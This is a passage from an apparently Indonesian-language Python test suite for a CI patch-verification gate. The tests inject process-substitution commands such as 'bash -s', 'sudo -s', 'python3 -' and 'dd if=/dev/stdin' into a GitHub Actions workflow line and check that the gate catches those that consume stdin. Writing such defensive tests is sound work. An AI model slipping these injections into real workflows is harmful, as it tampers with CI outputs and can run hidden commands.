                '>> "$GITHUB_OUTPUT"',
                "> >(exec -c cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru111 != isi_aksi111, \
        "suntikan aksi111 tidak menembak"
    with open(berkas_aksi111, "w", encoding="utf-8") as f:
        f.write(isi_baru111)
    rc, out = jalan(subexecopsi,
                    [sys.executable, GERBANG, "--semua"])
    periksa("opsi milik exec dilompati: exec -c cat adalah penguras — gerbang gagal (Audit 1031)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subexecopsi, ignore_errors=True)

    subtimeakh = klon(tmp, "subtimeakh")
    berkas_aksi112 = os.path.join(
        subtimeakh, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi112, encoding="utf-8") as f:
        isi_aksi112 = f.read()
    baris_aksi112 = [b for b in isi_aksi112.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru112 = isi_aksi112.replace(
            baris_aksi112,
            baris_aksi112.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(time -- cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru112 != isi_aksi112, \
        "suntikan aksi112 tidak menembak"
    with open(berkas_aksi112, "w", encoding="utf-8") as f:
        f.write(isi_baru112)
    rc, out = jalan(subtimeakh,
                    [sys.executable, GERBANG, "--semua"])
    periksa("time -- adalah akhir opsi: pembaca sesudahnya penguras — gerbang gagal (Audit 1032)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subtimeakh, ignore_errors=True)

    subexecset = klon(tmp, "subexecset")
    berkas_aksi113 = os.path.join(
        subexecset, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi113, encoding="utf-8") as f:
        isi_aksi113 = f.read()
    baris_aksi113 = [b for b in isi_aksi113.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru113 = isi_aksi113.replace(
            baris_aksi113,
            baris_aksi113.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(exec A=1 cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru113 != isi_aksi113, \
        "suntikan aksi113 tidak menembak"
    with open(berkas_aksi113, "w", encoding="utf-8") as f:
        f.write(isi_baru113)
    rc, out = jalan(subexecset,
                    [sys.executable, GERBANG, "--semua"])
    periksa("penetapan sesudah exec adalah nama program: bukan penguras — gerbang lolos (Audit 1033)", rc == 0)
    shutil.rmtree(subexecset, ignore_errors=True)

    subcmdkata = klon(tmp, "subcmdkata")
    berkas_aksi114 = os.path.join(
        subcmdkata, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi114, encoding="utf-8") as f:
        isi_aksi114 = f.read()
    baris_aksi114 = [b for b in isi_aksi114.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru114 = isi_aksi114.replace(
            baris_aksi114,
            baris_aksi114.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(command time cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru114 != isi_aksi114, \
        "suntikan aksi114 tidak menembak"
    with open(berkas_aksi114, "w", encoding="utf-8") as f:
        f.write(isi_baru114)
    rc, out = jalan(subcmdkata,
                    [sys.executable, GERBANG, "--semua"])
    periksa("kata kunci di balik command tak transparan: bukan penguras — gerbang lolos (Audit 1034)", rc == 0)
    shutil.rmtree(subcmdkata, ignore_errors=True)

    subfilter = klon(tmp, "subfilter")
    berkas_aksi118 = os.path.join(
        subfilter, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi118, encoding="utf-8") as f:
        isi_aksi118 = f.read()
    baris_aksi118 = [b for b in isi_aksi118.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru118 = isi_aksi118.replace(
            baris_aksi118,
            baris_aksi118.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(sha256sum; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru118 != isi_aksi118, \
        "suntikan aksi118 tidak menembak"
    with open(berkas_aksi118, "w", encoding="utf-8") as f:
        f.write(isi_baru118)
    rc, out = jalan(subfilter,
                    [sys.executable, GERBANG, "--semua"])
    periksa("filter aliran murni tanpa operand adalah penguras — gerbang gagal (Audit 1037)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subfilter, ignore_errors=True)

    subskrip = klon(tmp, "subskrip")
    berkas_aksi119 = os.path.join(
        subskrip, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi119, encoding="utf-8") as f:
        isi_aksi119 = f.read()
    baris_aksi119 = [b for b in isi_aksi119.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru119 = isi_aksi119.replace(
            baris_aksi119,
            baris_aksi119.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(jq -r .tag; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru119 != isi_aksi119, \
        "suntikan aksi119 tidak menembak"
    with open(berkas_aksi119, "w", encoding="utf-8") as f:
        f.write(isi_baru119)
    rc, out = jalan(subskrip,
                    [sys.executable, GERBANG, "--semua"])
    periksa("perintah beroperand filter: jq tanpa berkas adalah penguras — gerbang gagal (Audit 1038)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subskrip, ignore_errors=True)

    subinterp = klon(tmp, "subinterp")
    berkas_aksi120 = os.path.join(
        subinterp, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi120, encoding="utf-8") as f:
        isi_aksi120 = f.read()
    baris_aksi120 = [b for b in isi_aksi120.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru120 = isi_aksi120.replace(
            baris_aksi120,
            baris_aksi120.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(python3 -; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru120 != isi_aksi120, \
        "suntikan aksi120 tidak menembak"
    with open(berkas_aksi120, "w", encoding="utf-8") as f:
        f.write(isi_baru120)
    rc, out = jalan(subinterp,
                    [sys.executable, GERBANG, "--semua"])
    periksa("interpreter membaca skrip dari stdin: python3 - adalah penguras — gerbang gagal (Audit 1039)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subinterp, ignore_errors=True)

    submapfile = klon(tmp, "submapfile")
    berkas_aksi121 = os.path.join(
        submapfile, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi121, encoding="utf-8") as f:
        isi_aksi121 = f.read()
    baris_aksi121 = [b for b in isi_aksi121.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru121 = isi_aksi121.replace(
            baris_aksi121,
            baris_aksi121.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(mapfile; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru121 != isi_aksi121, \
        "suntikan aksi121 tidak menembak"
    with open(berkas_aksi121, "w", encoding="utf-8") as f:
        f.write(isi_baru121)
    rc, out = jalan(submapfile,
                    [sys.executable, GERBANG, "--semua"])
    periksa("builtin penampung tanpa batas menguras — gerbang gagal (Audit 1040)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(submapfile, ignore_errors=True)

    subddstdin = klon(tmp, "subddstdin")
    berkas_aksi122 = os.path.join(
        subddstdin, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi122, encoding="utf-8") as f:
        isi_aksi122 = f.read()
    baris_aksi122 = [b for b in isi_aksi122.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru122 = isi_aksi122.replace(
            baris_aksi122,
            baris_aksi122.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(dd if=/dev/stdin; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru122 != isi_aksi122, \
        "suntikan aksi122 tidak menembak"
    with open(berkas_aksi122, "w", encoding="utf-8") as f:
        f.write(isi_baru122)
    rc, out = jalan(subddstdin,
                    [sys.executable, GERBANG, "--semua"])
    periksa("dd if=/dev/stdin membaca stdin itu sendiri — gerbang gagal (Audit 1041)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subddstdin, ignore_errors=True)

    subbacktick = klon(tmp, "subbacktick")
    berkas_aksi123 = os.path.join(
        subbacktick, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi123, encoding="utf-8") as f:
        isi_aksi123 = f.read()
    baris_aksi123 = [b for b in isi_aksi123.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru123 = isi_aksi123.replace(
            baris_aksi123,
            baris_aksi123.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(cat `cat`; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru123 != isi_aksi123, \
        "suntikan aksi123 tidak menembak"
    with open(berkas_aksi123, "w", encoding="utf-8") as f:
        f.write(isi_baru123)
    rc, out = jalan(subbacktick,
                    [sys.executable, GERBANG, "--semua"])
    periksa("substitusi backtick dinilai isinya: penguras — gerbang gagal (Audit 1045)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subbacktick, ignore_errors=True)

    subkutipgabung = klon(tmp, "subkutipgabung")
    berkas_aksi124 = os.path.join(
        subkutipgabung, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi124, encoding="utf-8") as f:
        isi_aksi124 = f.read()
    baris_aksi124 = [b for b in isi_aksi124.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru124 = isi_aksi124.replace(
            baris_aksi124,
            baris_aksi124.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(c''at; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru124 != isi_aksi124, \
        "suntikan aksi124 tidak menembak"
    with open(berkas_aksi124, "w", encoding="utf-8") as f:
        f.write(isi_baru124)
    rc, out = jalan(subkutipgabung,
                    [sys.executable, GERBANG, "--semua"])
    periksa("penggabungan kutip bersebelahan membentuk nama perintah — gerbang gagal (Audit 1046)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subkutipgabung, ignore_errors=True)

    subsettr = klon(tmp, "subsettr")
    berkas_aksi125 = os.path.join(
        subsettr, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi125, encoding="utf-8") as f:
        isi_aksi125 = f.read()
    baris_aksi125 = [b for b in isi_aksi125.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru125 = isi_aksi125.replace(
            baris_aksi125,
            baris_aksi125.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(tr 'a-z' 'A-Z'; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru125 != isi_aksi125, \
        "suntikan aksi125 tidak menembak"
    with open(berkas_aksi125, "w", encoding="utf-8") as f:
        f.write(isi_baru125)
    rc, out = jalan(subsettr,
                    [sys.executable, GERBANG, "--semua"])
    periksa("set tr berkutip adalah operand himpunan: tetap menguras — gerbang gagal (Audit 1047)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsettr, ignore_errors=True)

    subspasikutip = klon(tmp, "subspasikutip")
    berkas_aksi126 = os.path.join(
        subspasikutip, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi126, encoding="utf-8") as f:
        isi_aksi126 = f.read()
    baris_aksi126 = [b for b in isi_aksi126.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru126 = isi_aksi126.replace(
            baris_aksi126,
            baris_aksi126.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(grep 'UT UH'; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru126 != isi_aksi126, \
        "suntikan aksi126 tidak menembak"
    with open(berkas_aksi126, "w", encoding="utf-8") as f:
        f.write(isi_baru126)
    rc, out = jalan(subspasikutip,
                    [sys.executable, GERBANG, "--semua"])
    periksa("operand berkutip berisi spasi satu token: pola grep menguras — gerbang gagal (Audit 1047)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subspasikutip, ignore_errors=True)

    subtac = klon(tmp, "subtac")
    berkas_aksi132 = os.path.join(
        subtac, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi132, encoding="utf-8") as f:
        isi_aksi132 = f.read()
    baris_aksi132 = [b for b in isi_aksi132.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru132 = isi_aksi132.replace(
            baris_aksi132,
            baris_aksi132.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(tac -s .; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru132 != isi_aksi132, \
        "suntikan aksi132 tidak menembak"
    with open(berkas_aksi132, "w", encoding="utf-8") as f:
        f.write(isi_baru132)
    rc, out = jalan(subtac,
                    [sys.executable, GERBANG, "--semua"])
    periksa("nilai -s tac adalah opsi: tac tetap penguras — gerbang gagal (Audit 1048)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subtac, ignore_errors=True)

    subpyi = klon(tmp, "subpyi")
    berkas_aksi131 = os.path.join(
        subpyi, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi131, encoding="utf-8") as f:
        isi_aksi131 = f.read()
    baris_aksi131 = [b for b in isi_aksi131.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru131 = isi_aksi131.replace(
            baris_aksi131,
            baris_aksi131.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(python3 -i skrip.py; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru131 != isi_aksi131, \
        "suntikan aksi131 tidak menembak"
    with open(berkas_aksi131, "w", encoding="utf-8") as f:
        f.write(isi_baru131)
    rc, out = jalan(subpyi,
                    [sys.executable, GERBANG, "--semua"])
    periksa("python3 -i jatuh ke REPL sesudah skrip: penguras — gerbang gagal (Audit 1049)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subpyi, ignore_errors=True)

    subsudoshell = klon(tmp, "subsudoshell")
    berkas_aksi130 = os.path.join(
        subsudoshell, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi130, encoding="utf-8") as f:
        isi_aksi130 = f.read()
    baris_aksi130 = [b for b in isi_aksi130.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru130 = isi_aksi130.replace(
            baris_aksi130,
            baris_aksi130.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(sudo -s; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru130 != isi_aksi130, \
        "suntikan aksi130 tidak menembak"
    with open(berkas_aksi130, "w", encoding="utf-8") as f:
        f.write(isi_baru130)
    rc, out = jalan(subsudoshell,
                    [sys.executable, GERBANG, "--semua"])
    periksa("sudo -s menjalankan shell pembaca perintah: penguras — gerbang gagal (Audit 1050)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsudoshell, ignore_errors=True)

    subexeckata = klon(tmp, "subexeckata")
    berkas_aksi127 = os.path.join(
        subexeckata, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi127, encoding="utf-8") as f:
        isi_aksi127 = f.read()
    baris_aksi127 = [b for b in isi_aksi127.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru127 = isi_aksi127.replace(
            baris_aksi127,
            baris_aksi127.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(exec time cat; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru127 != isi_aksi127, \
        "suntikan aksi127 tidak menembak"
    with open(berkas_aksi127, "w", encoding="utf-8") as f:
        f.write(isi_baru127)
    rc, out = jalan(subexeckata,
                    [sys.executable, GERBANG, "--semua"])
    periksa("kata kunci sesudah exec adalah nama program: bukan penguras — gerbang lolos (Audit 1051)", rc == 0)
    shutil.rmtree(subexeckata, ignore_errors=True)

    subawkset = klon(tmp, "subawkset")
    berkas_aksi128 = os.path.join(
        subawkset, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi128, encoding="utf-8") as f:
        isi_aksi128 = f.read()
    baris_aksi128 = [b for b in isi_aksi128.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru128 = isi_aksi128.replace(
            baris_aksi128,
            baris_aksi128.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(awk FS=: '{print}'; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru128 != isi_aksi128, \
        "suntikan aksi128 tidak menembak"
    with open(berkas_aksi128, "w", encoding="utf-8") as f:
        f.write(isi_baru128)
    rc, out = jalan(subawkset,
                    [sys.executable, GERBANG, "--semua"])
    periksa("penetapan awk sebelum program membatalkan perintah: bukan penguras — gerbang lolos (Audit 1052)", rc == 0)
    shutil.rmtree(subawkset, ignore_errors=True)

    submapredir = klon(tmp, "submapredir")
    berkas_aksi129 = os.path.join(
        submapredir, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi129, encoding="utf-8") as f:
        isi_aksi129 = f.read()
    baris_aksi129 = [b for b in isi_aksi129.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru129 = isi_aksi129.replace(
            baris_aksi129,
            baris_aksi129.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(mapfile < berkasIn; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru129 != isi_aksi129, \
        "suntikan aksi129 tidak menembak"
    with open(berkas_aksi129, "w", encoding="utf-8") as f:
        f.write(isi_baru129)
    rc, out = jalan(submapredir,
                    [sys.executable, GERBANG, "--semua"])
    periksa("redirect sesudah mapfile mengganti stdin: bukan penguras — gerbang lolos (Audit 1053)", rc == 0)
    shutil.rmtree(submapredir, ignore_errors=True)

    envsmutasi = klon(tmp, "envsmutasi")
    berkas_gerbang_2923b = os.path.join(
        envsmutasi, "tools", "verifikasi-patch.py")
    with open(berkas_gerbang_2923b, encoding="utf-8") as f:
        isi_gerbang_2923b = f.read()
    assert isi_gerbang_2923b.count(
        "_posisi_awal=False)") == 1, \
        "jangkar rekursi env -S berubah"
    with open(berkas_gerbang_2923b, "w",
              encoding="utf-8") as f:
        f.write(isi_gerbang_2923b.replace(
            "_posisi_awal=False)", "_posisi_awal=True)"))
    berkas_aksi2923b = os.path.join(
        envsmutasi, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi2923b, encoding="utf-8") as f:
        isi_aksi2923b = f.read()
    baris_tulis2923b = [b for b in isi_aksi2923b.splitlines()
                        if "tag_mentah" in b
                        and "GITHUB_OUTPUT" in b][0]
    isi_baru2923b = isi_aksi2923b.replace(
            baris_tulis2923b,
            baris_tulis2923b.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(env -S command cat; "
                "cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru2923b != isi_aksi2923b, \
        "suntikan aksi2923b tidak menembak"
    with open(berkas_aksi2923b, "w", encoding="utf-8") as f:
        f.write(isi_baru2923b)
    rc, out = jalan(envsmutasi,
                    [sys.executable, GERBANG, "--semua"])
    periksa("rekursi env -S diposisi-awalkan di klon: "
            "'command' di string -S terkupas sebagai "
            "builtin sehingga suntikan yang lolos di "
            "gerbang utuh (semantik Audit 987) kini gagal "
            "- vonis perilaku, bukan hitungan teks "
            "(Audit 2923)",
            rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(envsmutasi, ignore_errors=True)

    subchecksum = klon(tmp, "subchecksum")
    berkas_aksi133 = os.path.join(
        subchecksum, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi133, encoding="utf-8") as f:
        isi_aksi133 = f.read()
    baris_aksi133 = [b for b in isi_aksi133.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru133 = isi_aksi133.replace(
            baris_aksi133,
            baris_aksi133.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(sha1sum; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru133 != isi_aksi133, \
        "suntikan aksi133 tidak menembak"
    with open(berkas_aksi133, "w", encoding="utf-8") as f:
        f.write(isi_baru133)
    rc, out = jalan(subchecksum,
                    [sys.executable, GERBANG, "--semua"])
    periksa("sisa keluarga checksum adalah penguras — gerbang gagal (Audit 1055)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subchecksum, ignore_errors=True)

    subfilter3 = klon(tmp, "subfilter3")
    berkas_aksi134 = os.path.join(
        subfilter3, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi134, encoding="utf-8") as f:
        isi_aksi134 = f.read()
    baris_aksi134 = [b for b in isi_aksi134.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru134 = isi_aksi134.replace(
            baris_aksi134,
            baris_aksi134.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(fmt; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru134 != isi_aksi134, \
        "suntikan aksi134 tidak menembak"
    with open(berkas_aksi134, "w", encoding="utf-8") as f:
        f.write(isi_baru134)
    rc, out = jalan(subfilter3,
                    [sys.executable, GERBANG, "--semua"])
    periksa("filter teks tingkat-3 adalah penguras — gerbang gagal (Audit 1056)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subfilter3, ignore_errors=True)

    subkompres = klon(tmp, "subkompres")
    berkas_aksi135 = os.path.join(
        subkompres, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi135, encoding="utf-8") as f:
        isi_aksi135 = f.read()
    baris_aksi135 = [b for b in isi_aksi135.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru135 = isi_aksi135.replace(
            baris_aksi135,
            baris_aksi135.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(xz; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru135 != isi_aksi135, \
        "suntikan aksi135 tidak menembak"
    with open(berkas_aksi135, "w", encoding="utf-8") as f:
        f.write(isi_baru135)
    rc, out = jalan(subkompres,
                    [sys.executable, GERBANG, "--semua"])
    periksa("kompresor saudara gzip adalah penguras — gerbang gagal (Audit 1057)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subkompres, ignore_errors=True)

    subshell = klon(tmp, "subshell")
    berkas_aksi136 = os.path.join(
        subshell, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi136, encoding="utf-8") as f:
        isi_aksi136 = f.read()
    baris_aksi136 = [b for b in isi_aksi136.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru136 = isi_aksi136.replace(
            baris_aksi136,
            baris_aksi136.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(bash -s; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru136 != isi_aksi136, \
        "suntikan aksi136 tidak menembak"
    with open(berkas_aksi136, "w", encoding="utf-8") as f:
        f.write(isi_baru136)
    rc, out = jalan(subshell,
                    [sys.executable, GERBANG, "--semua"])
    periksa("shell membaca perintah dari stdin: penguras — gerbang gagal (Audit 1058)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subshell, ignore_errors=True)

    subsqlite = klon(tmp, "subsqlite")
    berkas_aksi137 = os.path.join(
        subsqlite, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi137, encoding="utf-8") as f:
        isi_aksi137 = f.read()
    baris_aksi137 = [b for b in isi_aksi137.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru137 = isi_aksi137.replace(
            baris_aksi137,
            baris_aksi137.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(sqlite3; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru137 != isi_aksi137, \
        "suntikan aksi137 tidak menembak"
    with open(berkas_aksi137, "w", encoding="utf-8") as f:
        f.write(isi_baru137)
    rc, out = jalan(subsqlite,
                    [sys.executable, GERBANG, "--semua"])
    periksa("sqlite3 membaca SQL dari stdin: penguras — gerbang gagal (Audit 1059)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subsqlite, ignore_errors=True)

    subopenssl = klon(tmp, "subopenssl")
    berkas_aksi138 = os.path.join(
        subopenssl, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi138, encoding="utf-8") as f:
        isi_aksi138 = f.read()
    baris_aksi138 = [b for b in isi_aksi138.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru138 = isi_aksi138.replace(
            baris_aksi138,
            baris_aksi138.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(openssl dgst -sha256; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru138 != isi_aksi138, \
        "suntikan aksi138 tidak menembak"
    with open(berkas_aksi138, "w", encoding="utf-8") as f:
        f.write(isi_baru138)
    rc, out = jalan(subopenssl,
                    [sys.executable, GERBANG, "--semua"])
    periksa("openssl dgst tanpa berkas adalah penguras — gerbang gagal (Audit 1060)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subopenssl, ignore_errors=True)

    subtar = klon(tmp, "subtar")
    berkas_aksi139 = os.path.join(
        subtar, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi139, encoding="utf-8") as f:
        isi_aksi139 = f.read()
    baris_aksi139 = [b for b in isi_aksi139.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru139 = isi_aksi139.replace(
            baris_aksi139,
            baris_aksi139.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(tar -tf -; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru139 != isi_aksi139, \
        "suntikan aksi139 tidak menembak"
    with open(berkas_aksi139, "w", encoding="utf-8") as f:
        f.write(isi_baru139)
    rc, out = jalan(subtar,
                    [sys.executable, GERBANG, "--semua"])
    periksa("tar membaca arsip dari stdin: penguras — gerbang gagal (Audit 1061)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subtar, ignore_errors=True)

    subgitstdin = klon(tmp, "subgitstdin")
    berkas_aksi140 = os.path.join(
        subgitstdin, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi140, encoding="utf-8") as f:
        isi_aksi140 = f.read()
    baris_aksi140 = [b for b in isi_aksi140.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru140 = isi_aksi140.replace(
            baris_aksi140,
            baris_aksi140.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(git hash-object --stdin; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru140 != isi_aksi140, \
        "suntikan aksi140 tidak menembak"
    with open(berkas_aksi140, "w", encoding="utf-8") as f:
        f.write(isi_baru140)
    rc, out = jalan(subgitstdin,
                    [sys.executable, GERBANG, "--semua"])
    periksa("git hash-object --stdin adalah penguras — gerbang gagal (Audit 1062)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subgitstdin, ignore_errors=True)

    subdiff = klon(tmp, "subdiff")
    berkas_aksi141 = os.path.join(
        subdiff, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi141, encoding="utf-8") as f:
        isi_aksi141 = f.read()
    baris_aksi141 = [b for b in isi_aksi141.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru141 = isi_aksi141.replace(
            baris_aksi141,
            baris_aksi141.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(diff - berkasIn; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru141 != isi_aksi141, \
        "suntikan aksi141 tidak menembak"
    with open(berkas_aksi141, "w", encoding="utf-8") as f:
        f.write(isi_baru141)
    rc, out = jalan(subdiff,
                    [sys.executable, GERBANG, "--semua"])
    periksa("operand '-' diff adalah stdin: penguras — gerbang gagal (Audit 1063)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subdiff, ignore_errors=True)

    subziplist = klon(tmp, "subziplist")
    berkas_aksi142 = os.path.join(
        subziplist, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi142, encoding="utf-8") as f:
        isi_aksi142 = f.read()
    baris_aksi142 = [b for b in isi_aksi142.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru142 = isi_aksi142.replace(
            baris_aksi142,
            baris_aksi142.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(zip a.zip -@; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru142 != isi_aksi142, \
        "suntikan aksi142 tidak menembak"
    with open(berkas_aksi142, "w", encoding="utf-8") as f:
        f.write(isi_baru142)
    rc, out = jalan(subziplist,
                    [sys.executable, GERBANG, "--semua"])
    periksa("zip -@ membaca daftar nama dari stdin: penguras — gerbang gagal (Audit 1064)", rc != 0 and rc != 124 and "Traceback" not in out)
    shutil.rmtree(subziplist, ignore_errors=True)

    subunshare = klon(tmp, "subunshare")
    berkas_aksi143 = os.path.join(
        subunshare, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi143, encoding="utf-8") as f:
        isi_aksi143 = f.read()
    baris_aksi143 = [b for b in isi_aksi143.splitlines()
